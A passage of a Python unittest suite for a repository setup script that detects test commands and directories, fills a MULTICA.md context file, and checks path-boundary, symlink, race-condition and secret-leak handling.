                    self.assertEqual(target.read_bytes(),original)

    def test_reserved_words_in_concrete_values_are_valid_but_placeholder_declarations_are_not(self):
        for key, values in (('service',('todo-api','pending-worker','tbd-cli')),
                            ('unit_test',('pytest -k pending','pytest -m TODO','npm run tbd-tests')),
                            ('related_repos',('todo-api -> pending-web',)),
                            ('feature_branch',('feature/todo-<slug>',))):
            for value in values:
                with self.subTest(key=key,value=value):
                    self.assertEqual(setup.validate_context_value(self.root,key,value),value)
                    self.assertFalse(setup.pending_context(value))
        for value in ('PENDING','TODO','TBD','pending','`TODO`','TODO: fill this field','<!-- fill -->'):
            for key in ('service','unit_test'):
                with self.subTest(key=key,value=value),self.assertRaises(setup.SetupError):
                    setup.validate_context_value(self.root,key,value)

    def test_bilingual_concrete_slug_and_command_complete_inspect_and_repeat_without_questions(self):
        for language in ('zh_CN','en_US'):
            with self.subTest(language=language):
                target=self.root/'MULTICA.md'
                target.unlink(missing_ok=True)
                self.finish(language)
                self.node(workspaces=['packages/*'],scripts={})
                original=target.read_bytes()+('\n# Owner notes\n'+SECRET+'\n').encode()
                partial=original.replace(b'catalog-service',b'PENDING').replace(b'pnpm run test',b'TODO')
                target.write_bytes(partial)
                plan=setup.plan_completion(self.root,language)
                self.assertEqual(plan['missing'],['service','unit_test'])
                self.assertEqual(self.report('--mode','check',code=2)['context']['status'],'BLOCKED')
                inputs,output=self.answer(plan,['todo-api','pytest -k pending'])
                self.assertEqual(inputs.call_count,2)
                self.assertNotIn(SECRET,output)
                setup.write_completion(plan)
                expected=original.replace(b'catalog-service',b'todo-api').replace(b'pnpm run test',b'pytest -k pending')
                self.assertEqual(target.read_bytes(),expected)
                report=self.report('--mode','check',code=2)
                self.assertEqual(report['context']['status'],'STATIC_OK',report['context']['issues'])
                self.assertEqual(report['context']['optional_pending'],[])
                self.assertNotIn(SECRET,json.dumps(report))
                repeat=setup.plan_completion(self.root,language)
                self.assertEqual(repeat['missing'],[])
                with mock.patch('builtins.input') as inputs:
                    setup.collect_completion(repeat,True)
                inputs.assert_not_called()
                self.assertFalse(setup.write_completion(repeat))
                self.assertEqual(target.read_bytes(),expected)

    def test_duplicate_conflicting_and_unsafe_definitions_stop_safely(self):
        self.finish()
        target = self.root / 'MULTICA.md'
        original = target.read_bytes()
        for changed in (original + b'\nunit_test: pnpm run test\n',
                        original.replace(b'unit_test: pnpm run test', b'unit_test: different-runner'),
                        original.replace(b'tests/e2e/', b'../outside/')):
            target.write_bytes(changed)
            with self.assertRaises(setup.SetupError):
                setup.plan_completion(self.root)
            self.assertEqual(target.read_bytes(), changed)

    def test_revision_race_and_concurrent_creator_preserve_winner(self):
        for existing in (False, True):
            with self.subTest(existing=existing):
                target = self.root / 'MULTICA.md'
                target.unlink(missing_ok=True)
                if existing:
                    self.finish()
                plan = setup.plan_completion(self.root)
                winner = b'# concurrent owner\r\n'
                target.write_bytes(winner)
                with self.assertRaises(setup.SetupError):
                    setup.write_completion(plan)
                self.assertEqual(target.read_bytes(), winner)
                self.assertEqual(list(self.root.glob('.multica-context-*')), [])

    def test_new_atomic_publication_and_replace_recheck_races(self):
        self.known()
        plan = setup.plan_completion(self.root)
        self.answer(plan, ['catalog-service', 'n'])
        real_link = setup.os.link
        target = self.root / 'MULTICA.md'
        def race(source, destination):
            target.write_bytes(b'winner')
            return real_link(source, destination)
        with mock.patch.object(setup.os, 'link', side_effect=race), self.assertRaises(setup.SetupError):
            setup.write_completion(plan)
        self.assertEqual(target.read_bytes(), b'winner')
        self.assertEqual(list(self.root.glob('.multica-context-*')), [])

        target.unlink()
        self.finish()
        target.write_bytes(target.read_bytes().replace(b'catalog-service',b'PENDING'))
        plan=setup.plan_completion(self.root)
        self.answer(plan,['replacement-service'])
        real_chmod=setup.os.chmod
        def replacement_race(path, mode):
            target.write_bytes(b'existing winner')
            return real_chmod(path, mode)
        with mock.patch.object(setup.os,'chmod',side_effect=replacement_race), self.assertRaises(setup.SetupError):
            setup.write_completion(plan)
        self.assertEqual(target.read_bytes(),b'existing winner')
        self.assertEqual(list(self.root.glob('.multica-context-*')),[])

    def test_nonterminal_required_gap_and_eof_never_persist(self):
        plan = setup.plan_completion(self.root)
        with mock.patch('builtins.input') as inputs, self.assertRaises(setup.SetupError):
            setup.collect_completion(plan, False)
        inputs.assert_not_called()
        with mock.patch('builtins.input', side_effect=['backend', EOFError]), self.assertRaises(EOFError):
            setup.collect_completion(plan, True)
        self.assertFalse((self.root / 'MULTICA.md').exists())


class NestedDiscoveryTests(ProjectSetupFixture):
    def test_arbitrary_nested_manifests_fill_pending_with_provenance_and_never_execute(self):
        self.write('products/store/widget/package.json', json.dumps(dict(
            packageManager='npm@10', scripts={'test:unit': 'vitest run', 'build': 'vite build'})))
        (self.root / 'products/store/widget/tests/e2e').mkdir(parents=True)
        (self.root / 'products/store/widget/tests/api').mkdir(parents=True)
        plan = setup.plan_completion(self.root)
        self.assertEqual(plan['values']['unit_test'], 'cd "products/store/widget" && npm run test:unit')
        self.assertEqual(plan['values']['ui_test_path'], 'products/store/widget/tests/e2e/')
        self.assertEqual(plan['values']['api_test_path'], 'products/store/widget/tests/api/')
        self.assertIn('products/store/widget/package.json', plan['sources']['unit_test'])
        setup.onboard_completion(plan, False)
        setup.write_completion(plan)
        content = (self.root / 'MULTICA.md').read_bytes()
        repeat = setup.plan_completion(self.root)
        setup.onboard_completion(repeat, False)
        self.assertFalse(setup.write_completion(repeat))
        self.assertEqual((self.root / 'MULTICA.md').read_bytes(), content)

    def test_multiple_component_commands_and_test_scopes_remain_choices(self):
        for name in ('products/catalog', 'services/orders'):
            self.write(name + '/pytest.ini', '[pytest]\n')
            self.write(name + '/pyproject.toml', '[project]\nname="component"\n')
            (self.root / name / 'tests/api').mkdir(parents=True)
        plan = setup.plan_completion(self.root)
        self.assertEqual(plan['values']['layout'], 'monorepo')
        self.assertIn('unit_test', plan['missing'])
        self.assertIn('api_test_path', plan['missing'])
        self.assertEqual(len(plan['candidates']['unit_test']), 2)
        self.assertEqual(len(plan['candidates']['api_test_path']), 2)
        self.assertTrue(plan['warnings'])

    def test_exclusions_depth_and_preserved_existing_declarations(self):
        for name in ('node_modules/dependency', '.cache/package', 'vendor/tool', 'a/b/c/d/e/f/g'):
            self.write(name + '/pytest.ini', '[pytest]\n')
            self.write(name + '/pyproject.toml', '[project]\nname="component"\n')
        plan = setup.plan_completion(self.root)
        self.assertIn('unit_test', plan['missing'])
        self.write('apps/core/pytest.ini', '[pytest]\n')
        plan['values']['unit_test'] = 'python -m unittest discover'
        plan['missing'].remove('unit_test')
        setup.write_completion(plan)
        repeated = setup.plan_completion(self.root)
        self.assertEqual(repeated['values']['unit_test'], 'python -m unittest discover')

    def test_static_config_declares_custom_test_directory_without_execution(self):
        self.write('apps/portal/playwright.config.ts', "export default defineConfig({testDir: './quality/browser',});\n")
        (self.root / 'apps/portal/quality/browser').mkdir(parents=True)
        self.write('services/billing/pyproject.toml', '[tool.pytest.ini_options]\ntestpaths=["quality/contracts"]\n')
        (self.root / 'services/billing/quality/contracts').mkdir(parents=True)
        plan = setup.plan_completion(self.root)
        self.assertEqual(plan['values']['ui_test_path'], 'apps/portal/quality/browser/')
        self.assertIn('playwright.config.ts:testDir (literal)', plan['sources']['ui_test_path'])
        if setup.tomllib is not None:
            self.assertIn('quality/contracts', plan['candidates']['unit_test'][0]['source'])
        self.assertIn('api_test_path', plan['missing'])

    def test_one_known_command_does_not_hide_other_project_unknown_scope(self):
        self.write('apps/shop/package.json', json.dumps(dict(packageManager='npm@10', scripts={'test': 'vitest run'})))
        self.write('custom/orders/package.json', json.dumps(dict(scripts={'test': 'vitest run'})))
        self.write('custom/orders/package-lock.json', '{}')
        self.write('custom/orders/yarn.lock', '')
        plan = setup.plan_completion(self.root)
        self.assertIn('unit_test', plan['missing'])
        self.assertEqual(len(plan['candidates']['unit_test']), 1)
        self.assertEqual(plan['values']['layout'], 'monorepo')

    def test_fixture_manifests_and_test_config_do_not_establish_extra_projects(self):
        self.write('services/one/pyproject.toml', '[project]\nname="one"\n')
        self.write('services/one/quality/pytest.ini', '[pytest]\n')
        self.write('tests/fixtures/fake/package.json', '{ invalid fixture data')
        self.write('__fixtures__/fake/pyproject.toml', '{ invalid fixture data')
        plan = setup.plan_completion(self.root)
        self.assertIn('layout', plan['missing'])
        self.assertIn('unit_test', plan['missing'])
        self.assertEqual(plan['candidates']['unit_test'][0]['value'], 'cd "services/one/quality" && python -m pytest')

    def test_config_relative_parent_paths_normalize_inside_repo_without_weakening_boundary(self):
        self.write('apps/portal/playwright.config.ts', "export default {testDir: '../shared/browser',};\n")
        (self.root / 'apps/shared/browser').mkdir(parents=True)
        plan = setup.plan_completion(self.root)
        self.assertEqual(plan['values']['ui_test_path'], 'apps/shared/browser/')
        self.write('apps/portal/playwright.config.ts', "// testDir: '../shared/browser',\nexport default {testDir: '../../../../outside',};\n")
        plan = setup.plan_completion(self.root)
        self.assertIn('ui_test_path', plan['missing'])
        self.assertTrue(plan['warnings'])
        with self.assertRaises(setup.SetupError):
            setup.safe_path(self.root, '../outside')

    def test_comment_strings_and_dynamic_config_values_are_not_directory_facts(self):
        self.assertEqual(setup.literal_test_directories('''
// testDir: './fake',
const example = "testDir: './fake',";
export default { // testDir: './fake',
  /* testDir: './fake', */
  testDir: process.env.TEST_PATH,
  other: `testDir: './fake',`,
  'testDir': './quality/browser',
};
'''), [])

    def test_only_supported_actual_export_establishes_test_directory(self):
        for content, expected in [
                ("const example={testDir:'./old'}; export default {testDir:'./actual'};", ['./actual']),
                ("export default defineConfig({testDir:'../e2e',use:{...devices['Desktop'],...(remote?{trace:'on'}:{})}})", ['../e2e']),
                ("module.exports = {testDir:'./actual'};", ['./actual']),
                ("const example={testDir:'./old'}; export default {testDir:process.env.TEST_DIR};", []),
                ("export default {testDir:'./old',testDir:process.env.TEST_DIR};", []),
                ("export default {testDir:'./old',...overrides};", []),
                ("export default {...overrides,testDir:'./old'};", []),
                ("export default defineConfig({testDir:'./old'},overrides);", []),
                ("export default {testDir:'./old',[key]:value};", []),
                ("export default {testDir:'./old',get testDir(){return process.env.TEST_DIR}};", []),
                ("const config={testDir:'./old'}; export default config;", [])]:
            with self.subTest(content=content):
                self.assertEqual(setup.literal_test_directories(content), expected)

    def test_unresolved_or_unsafe_export_never_falls_back_to_conventional_directory(self):
        (self.root / 'tests/e2e').mkdir(parents=True)
        (self.root / 'old').mkdir()
        self.write('not-dir', 'ordinary file')
        for exported in ("{testDir:process.env.TEST_DIR}", "{testDir:'./old',...overrides}",
                         "{testDir:'../outside'}", "{testDir:'missing/../tests/e2e'}", "{testDir:'not-dir/../tests/e2e'}"):
            with self.subTest(exported=exported):
                self.write('playwright.config.ts', "const example={testDir:'./old'}; export default " + exported)
                plan = setup.plan_completion(self.root)
                self.assertIn('ui_test_path', plan['missing'])
                self.assertTrue(plan['warnings'])

    def test_symlink_segment_before_parent_traversal_is_rejected_without_fallback(self):
        outside = Path(self.tmp.name) / 'outside'
        (outside / 'child').mkdir(parents=True)
        (outside / 'tests/e2e').mkdir(parents=True)
        (self.root / 'tests/e2e').mkdir(parents=True)
        link = self.root / 'link'
        try:
            link.symlink_to(outside / 'child', target_is_directory=True)
        except OSError:
            self.skipTest('Symlink creation requires host support; covered by the isolated POSIX run.')
        self.write('playwright.config.ts', "export default {testDir:'link/../tests/e2e'}")
        plan = setup.plan_completion(self.root)
        self.assertIn('ui_test_path', plan['missing'])
        self.assertTrue(plan['warnings'])

    def test_config_scope_preserves_other_projects_conventional_candidates(self):
        for name in ('apps/a', 'apps/b'):
            self.write(name + '/package.json', '{}')
            (self.root / name / 'tests/e2e').mkdir(parents=True)
        (self.root / 'apps/a/quality/browser').mkdir(parents=True)
        # A nested config still belongs to project A, rather than its tests folder.
        for config, relative in (('apps/a/playwright.config.ts', './quality/browser'),
                                 ('apps/a/tests/playwright/playwright.config.ts', '../../quality/browser')):
            with self.subTest(config=config):
                self.write(config, "export default {testDir:'" + relative + "'}")
                plan = setup.plan_completion(self.root)
                self.assertIn('ui_test_path', plan['missing'])
                self.assertEqual({candidate['value'] for candidate in plan['candidates']['ui_test_path']},
                                 {'apps/a/quality/browser/', 'apps/b/tests/e2e/'})
                (self.root / config).unlink()

    def test_unresolved_project_config_keeps_sibling_candidates_without_claiming_uniqueness(self):
        for name in ('apps/a', 'apps/b'):
            self.write(name + '/package.json', '{}')
            (self.root / name / 'tests/e2e').mkdir(parents=True)
        for value in ('process.env.TEST_DIR', "'../../../../outside'"):
            with self.subTest(value=value):
                self.write('apps/a/tests/playwright/playwright.config.ts', 'export default {testDir:' + value + '}')
                plan = setup.plan_completion(self.root)
                self.assertIn('ui_test_path', plan['missing'])
                self.assertEqual({candidate['value'] for candidate in plan['candidates']['ui_test_path']}, {'apps/b/tests/e2e/'})

    def test_partial_traversal_preserves_positive_layout_and_configured_directory_evidence(self):
        self.write('apps/shop/package.json', json.dumps(dict(packageManager='npm@10', scripts={'test': 'vitest run'})))
        self.write('services/api/pyproject.toml', '[project]\nname="api"\n')
        self.write('apps/shop/playwright.config.ts', "export default {testDir: './quality/browser',};\n")
        (self.root / 'apps/shop/quality/browser').mkdir(parents=True)
        (self.root / 'a/b/c/d/e/f/g').mkdir(parents=True)
        plan = setup.plan_completion(self.root)
        self.assertTrue(any('depth limit' in warning for warning in plan['warnings']))
        self.assertEqual(plan['values']['layout'], 'monorepo')
        self.assertEqual(plan['values']['ui_test_path'], 'apps/shop/quality/browser/')
        self.assertIn('unit_test', plan['missing'])


class RecommendedOnboardingTests(ProjectSetupFixture):
    def onboard(self, plan, answers=(), **kwargs):
        output=io.StringIO()
        with mock.patch('builtins.input',side_effect=list(answers)) as inputs, contextlib.redirect_stdout(output):
            setup.onboard_completion(plan,True,**kwargs)
        self.assertNotIn(SECRET,output.getvalue())
        return inputs

    def test_unknown_bilingual_required_choices_recur_until_resolved(self):
        for language in ('zh_CN', 'en_US'):
            with self.subTest(language=language):
                target = self.root / 'MULTICA.md'; target.unlink(missing_ok=True)
                plan = setup.plan_completion(self.root, language)
                self.assertEqual(self.onboard(plan, [''] * 4).call_count, 4)
                self.assertTrue(set(plan['missing']) >= {'layout', 'ui_test_path', 'api_test_path', 'unit_test'})
                setup.write_completion(plan)
                original = target.read_bytes()
                self.assertNotIn(b'N/A:', original)
                repeat = setup.plan_completion(self.root, language)
                self.assertEqual(self.onboard(repeat, [''] * 4, cached=True).call_count, 4)
                self.assertFalse(setup.write_completion(repeat))
                self.assertEqual(target.read_bytes(), original)

    def test_cached_required_gaps_resolve_without_optional_questionnaire(self):
        plan = setup.plan_completion(self.root)
        self.onboard(plan, [''] * 4)
        setup.write_completion(plan)
        resolved = setup.plan_completion(self.root)
        # Summary, API purpose, explicit UI/API responsibility, real command.
        inputs = self.onboard(resolved, ['2', '2', '2', '1', 'python -m unittest'], cached=True)
        self.assertEqual(inputs.call_count, 5)
        setup.write_completion(resolved)
        original = (self.root / 'MULTICA.md').read_bytes()
        self.assertEqual(setup.inspect_context(self.root, original.decode())['status'], 'STATIC_OK')
        repeat = setup.plan_completion(self.root)
        self.onboard(repeat, cached=True).assert_not_called()
        self.assertFalse(setup.write_completion(repeat))
        self.assertEqual((self.root / 'MULTICA.md').read_bytes(), original)

    def test_existing_custom_branches_are_never_replaced_by_defaults(self):
        for language in ('zh_CN', 'en_US'):
            with self.subTest(language=language):
                target = self.root / 'MULTICA.md'; target.unlink(missing_ok=True)
                plan = setup.plan_completion(self.root, language)
                self.onboard(plan, ['2', '2', '2', '1', 'python -m unittest'])
                plan['values'].update(deploy_branch='deploy/<ISSUE-KEY>', feature_branch='work/<slug>')
                setup.write_completion(plan)
                original = target.read_bytes()
                repeat = setup.plan_completion(self.root, language)
                self.assertEqual(repeat['values']['deploy_branch'], 'deploy/<ISSUE-KEY>')
                self.assertEqual(repeat['values']['feature_branch'], 'work/<slug>')
                self.onboard(repeat, cached=True).assert_not_called()
                self.assertFalse(setup.write_completion(repeat))
                self.assertEqual(target.read_bytes(), original)

    def test_bilingual_recommended_branch_values_match_display_and_saved_values(self):
        for language in ('zh_CN','en_US'):
            with self.subTest(language=language):
                target=self.root/'MULTICA.md'; target.unlink(missing_ok=True)
                plan=setup.plan_completion(self.root,language)
                output=io.StringIO()
                with mock.patch('builtins.input',return_value=''), contextlib.redirect_stdout(output):
                    setup.onboard_completion(plan,True)
                setup.write_completion(plan)
                saved=setup.plan_completion(self.root,language)
                self.assertEqual(plan['values']['deploy_branch'], 'dev')
                self.assertEqual(saved['values']['deploy_branch'], 'dev')
                for key,value in setup.BRANCH_DEFAULTS.items():
                    self.assertIn(value,output.getvalue())
                    self.assertEqual(plan['values'][key],value)
                    self.assertEqual(saved['values'][key],value)
                original=target.read_bytes()
                self.onboard(saved,['']*4,cached=True)
                self.assertFalse(setup.write_completion(saved))
                self.assertEqual(target.read_bytes(),original)

    def test_existing_release_branch_is_preserved_by_recommended_completion(self):
        for language in ('zh_CN', 'en_US'):
            with self.subTest(language=language):
                target = self.root / 'MULTICA.md'
                target.unlink(missing_ok=True)
                plan = setup.plan_completion(self.root, language)
                self.onboard(plan, ['2', '2', '2', '1', 'python -m unittest'])
                plan['values']['deploy_branch'] = 'release/<ISSUE-KEY>-<slug>'
                setup.write_completion(plan)
                original = target.read_bytes()
                repeat = setup.plan_completion(self.root, language)
                setup.recommended_completion(repeat)
                self.assertEqual(repeat['values']['deploy_branch'], 'release/<ISSUE-KEY>-<slug>')
                self.assertFalse(setup.write_completion(repeat))
                self.assertEqual(target.read_bytes(), original)

    def test_summary_separates_required_gaps_from_deferred_optional_count(self):
        plan=setup.plan_completion(self.root)
        optional=sum(key in setup.OPTIONAL_CONTEXT for key in plan['missing'])
        output=io.StringIO()
        with mock.patch('builtins.input',return_value='') as inputs, contextlib.redirect_stdout(output):
            setup.onboard_completion(plan,True)
        self.assertEqual(inputs.call_count, 4)
        text=output.getvalue()
        pending=text.split('Pending before execution:', 1)[1].split('Advanced optional details deferred:', 1)[0]
        for key in ('layout','ui_test_path','api_test_path','unit_test'):
            self.assertIn(setup.onboarding_label(key).split(' / ')[-1],pending)
        for key in setup.OPTIONAL_CONTEXT:
            self.assertNotIn(setup.onboarding_label(key),pending)
        self.assertIn('Advanced optional details deferred: %d' % optional,text)
        self.assertEqual(optional,sum(key in setup.OPTIONAL_CONTEXT for key in plan['missing']))

    def test_completed_context_does_not_probe_naming_sources(self):
        plan=setup.plan_completion(self.root)
        values=dict(layout='backend',service='confirmed-id',ui_test_path='N/A: no UI',
                    api_test_path='N/A: no API',unit_test='python -m unittest')
        for key in plan['missing'][:]:
            plan['values'][key]=values.get(key,'N/A: explicitly confirmed inapplicable')
            plan['missing'].remove(key)
        setup.write_completion(plan)
        target=self.root/'MULTICA.md'
        original=target.read_bytes()
        self.write('package.json','{ malformed '+SECRET)
        for interactive in (False,True):
            with self.subTest(interactive=interactive):
                complete=setup.plan_completion(self.root)
                self.assertEqual(complete['missing'],[])
                with mock.patch.object(setup,'project_recommendation',side_effect=AssertionError('unnecessary naming probe')), \
                        mock.patch('builtins.input') as inputs:
                    setup.onboard_completion(complete,interactive)
                inputs.assert_not_called()
                self.assertFalse(setup.write_completion(complete))
                self.assertEqual(target.read_bytes(),original)
        # The interactive summary also needs no naming probe when only another
        # required fact is pending in the already planned snapshot.
        complete=setup.plan_completion(self.root)
        complete['missing'].append('layout')
        complete['values'].pop('layout')
        with mock.patch.object(setup,'project_recommendation',side_effect=AssertionError('unnecessary naming probe')), \
                mock.patch('builtins.input',return_value='') as inputs, contextlib.redirect_stdout(io.StringIO()):
            setup.onboard_completion(complete,True)
        self.assertEqual(inputs.call_count, 1)
        self.assertIn('layout',complete['missing'])
        # Required detection remains strict when context still needs evidence.
        target.write_bytes(original.replace(b'unit_test: python -m unittest',b'unit_test: PENDING').replace(
            b'| python -m unittest |',b'| PENDING |'))
        with self.assertRaises(setup.SetupError):
            setup.plan_completion(self.root)

    def test_reliable_new_evidence_only_fills_pending_and_preserves_declared_facts(self):
        self.node(name='@team/catalog',packageManager='pnpm@9',workspaces=['apps/*'])
        plan=setup.plan_completion(self.root)
        self.onboard(plan,['']*3)
        self.assertEqual(plan['values']['service'],'team-catalog')
        setup.write_completion(plan)
        target=self.root/'MULTICA.md'
        original=b'\xef\xbb\xbf'+target.read_bytes().replace(b'\n',b'\r\n')+('\r\n'+SECRET+'\r\n').encode()
        target.write_bytes(original)
        (self.root/'tests/api').mkdir(parents=True)
        repeat=setup.plan_completion(self.root)
        self.onboard(repeat,[''],cached=True)
        self.assertEqual(repeat['values']['api_test_path'],'tests/api/')
        self.assertEqual(repeat['values']['service'],'team-catalog')
        setup.write_completion(repeat)
        changed=target.read_bytes()
        self.assertTrue(changed.startswith(b'\xef\xbb\xbf'))
        self.assertTrue(changed.endswith((SECRET+'\r\n').encode()))
        self.assertNotIn(b'\n',changed.replace(b'\r\n',b''))
        self.assertIn(b'| **API manifest** | tests/api/ |',changed)
        self.assertIn(b'| **UI',changed)

    def test_existing_declaration_is_not_replaced_by_recommendation_or_detection(self):
        self.node(name='@team/new-name',packageManager='npm@10',workspaces=['apps/*'])
        plan=setup.plan_completion(self.root)
        self.onboard(plan,['']*3)
        setup.write_completion(plan)
        target=self.root/'MULTICA.md'
        content=target.read_bytes().replace(b'team-new-name',b'confirmed-id')
        content=content.replace(b'| **API manifest** | PENDING |',b'| **API manifest** | unavailable/api/ |')
        target.write_bytes(content)
        (self.root/'tests/api').mkdir(parents=True)
        repeat=setup.plan_completion(self.root)
        self.onboard(repeat,['']*3,cached=True)
        self.assertEqual(repeat['values']['service'],'confirmed-id')
        self.assertIn('api_test_path',repeat['missing'])
        self.assertFalse(setup.write_completion(repeat))
        self.assertEqual(target.read_bytes(),content)

    def test_cancellation_before_write_and_unicode_slug_is_deterministic(self):
        for answer in ('q',EOFError,KeyboardInterrupt):
            plan=setup.plan_completion(self.root)
            with mock.patch('builtins.input',side_effect=[answer]), contextlib.redirect_stdout(io.StringIO()):
                with self.assertRaises((EOFError,KeyboardInterrupt)):
                    setup.onboard_completion(plan,True)
            self.assertFalse((self.root/'MULTICA.md').exists())
        self.write('package.json',json.dumps({'name':'纯中文'}))
        proposal=setup.project_recommendation(self.root)
        self.assertRegex(proposal,r'^project-[0-9a-f]{10}$')
        self.assertEqual(setup.project_recommendation(self.root),proposal)

    def test_guided_custom_validation_and_not_configured_unit_remains_pending(self):
        self.assertIn('Enter defers',setup.context_guidance('unit_test',allow_defer=True))
        self.assertNotIn('Enter is invalid',setup.context_guidance('unit_test',allow_defer=True))
        (self.root/'automation/ui').mkdir(parents=True)
        plan=setup.plan_completion(self.root)
        self.onboard(plan,['invalid','2','3','../outside','automation/ui','2','3'])
        self.assertEqual(plan['values']['ui_test_path'],'automation/ui/')
        self.assertTrue(plan['values']['api_test_path'].startswith('N/A:'))
        self.assertIn('unit_test',plan['missing'])
        setup.write_completion(plan)
        text=(self.root/'MULTICA.md').read_text(encoding='utf-8')
        self.assertIn('unit_test: PENDING',text)
        self.assertNotIn(SECRET,text)
        self.assertEqual(setup.inspect_context(self.root,text)['status'],'BLOCKED')


class PythonProjectSetupTests(ProjectSetupFixture):
    def test_ancestor_alias_is_canonicalized_but_repo_and_descendant_links_are_rejected(self):
        alias=Path(self.tmp.name)/'ancestor alias'
        try:
            alias.symlink_to(self.root.parent,target_is_directory=True)
        except OSError:
            if os.name=='nt':
                return  # Windows may deny symlink creation without developer mode.
            raise
        aliased_root=alias/self.root.name
        self.assertEqual(setup.checked_repo(aliased_root),self.root.resolve())
        self.node(workspaces=['packages/*'])
        for name in ('tests/e2e','tests/api'):
            (self.root/name).mkdir(parents=True)
        self.assertEqual(setup.safe_path(aliased_root,'package.json'),(self.root/'package.json').resolve())
        fields,_=setup.detect(aliased_root,setup.argparse.Namespace())
        self.assertEqual(fields['layout']['value'],'monorepo')
        plan=setup.plan_completion(aliased_root)
        with mock.patch('builtins.input',side_effect=['catalog-service','n']):
            setup.collect_completion(plan,True)
        self.assertTrue(setup.write_completion(plan))
        content=(self.root/'MULTICA.md').read_bytes()
        self.assertEqual(setup.inspect_context(aliased_root,content.decode())['status'],'STATIC_OK')
        repeat=setup.plan_completion(aliased_root)
        self.assertEqual(repeat['missing'],[])
        self.assertFalse(setup.write_completion(repeat))
        self.assertEqual((self.root/'MULTICA.md').read_bytes(),content)
        with self.assertRaises(setup.SetupError):
            setup.safe_path(aliased_root,'../outside.json')
        linked_repo=Path(self.tmp.name)/'linked repo'
        linked_repo.symlink_to(self.root,target_is_directory=True)
        with self.assertRaises(setup.SetupError):
            setup.checked_repo(linked_repo)
        with self.assertRaises(setup.SetupError):
            setup.safe_path(linked_repo,'package.json')
        (self.root/'package.json').unlink()
        (self.root/'package.json').symlink_to(Path(self.tmp.name)/'outside.json')
        (self.root/'MULTICA.md').unlink()
        with self.assertRaises(setup.SetupError):
            setup.plan_completion(alias/self.root.name)

    def test_real_entry_from_other_cwd_with_unicode_quotes_modes_and_arrays(self):
        self.node()
        caller=Path(self.tmp.name)/'other cwd'; caller.mkdir()
        before=Path.cwd()
        for mode,expected in (('dry-run',0),('run',0),('run',0),('check',2)):
            result=subprocess.run([sys.executable,str(ROOT/'scripts/multica-sync/project_setup.py'),
                                   '--repo',str(self.root),'--mode',mode,'--output','json','--language','en_US',
                                   '--layout','backend','--unit-test-command','runner "quoted 测试"',
                                   '--platform','jira','--platform','figma'],cwd=caller,
                                  capture_output=True,text=True,encoding='utf-8',timeout=30)
            self.assertEqual(result.returncode,expected,result.stderr)
            report=json.loads(result.stdout)
            self.assertEqual(report['context']['fields']['unit_test']['value'],'runner "quoted 测试"')
            self.assertEqual([p['name'] for p in report['selected_platforms']['selected']],['jira','figma'])
            self.assertEqual(Path.cwd(),before)
            if mode=='dry-run': self.assertFalse((self.root/'MULTICA.md').exists())

    def test_real_entry_propagates_input_errors_and_blocked_check(self):
        script=ROOT/'scripts/multica-sync/project_setup.py'
        for repo,mode,expected in ((self.root/'missing','run',1),(self.root,'check',2)):
            result=subprocess.run([sys.executable,str(script),'--repo',str(repo),'--mode',mode,'--output','json'],
                                  capture_output=True,text=True,encoding='utf-8',timeout=30)
            self.assertEqual(result.returncode,expected,result.stderr)

    def test_standalone_setup_uses_checked_repo_and_inspect_context_accepts_bold_branches(self):
        self.node()
        with mock.patch.object(setup, 'checked_repo', side_effect=setup.SetupError('Product repo links and reparse points are not supported.')) as checked:
            with self.assertRaisesRegex(setup.SetupError, 'links and reparse points'):
                setup.setup(setup.argparse.Namespace(repo=str(self.root), mode='dry-run', language='en_US', platform=[]))
        checked.assert_called_once_with(str(self.root))
        plan = setup.plan_completion(self.root, 'en_US')
        with mock.patch('builtins.input', side_effect=['backend', 'N/A: library', 'N/A: no UI', 'N/A: no API', 'pnpm run test', 'n']):
            setup.collect_completion(plan, True)
        setup.write_completion(plan)
        text = (self.root / 'MULTICA.md').read_text(encoding='utf-8')
        bold_text = text.replace('| deploy branch |', '| **deploy branch** |').replace('| feature branch |', '| **feature branch** |')
        self.assertIn('| **deploy branch** |', bold_text)
        self.assertEqual(setup.inspect_context(self.root, bold_text)['status'], 'STATIC_OK')


if __name__ == '__main__':
    unittest.main()
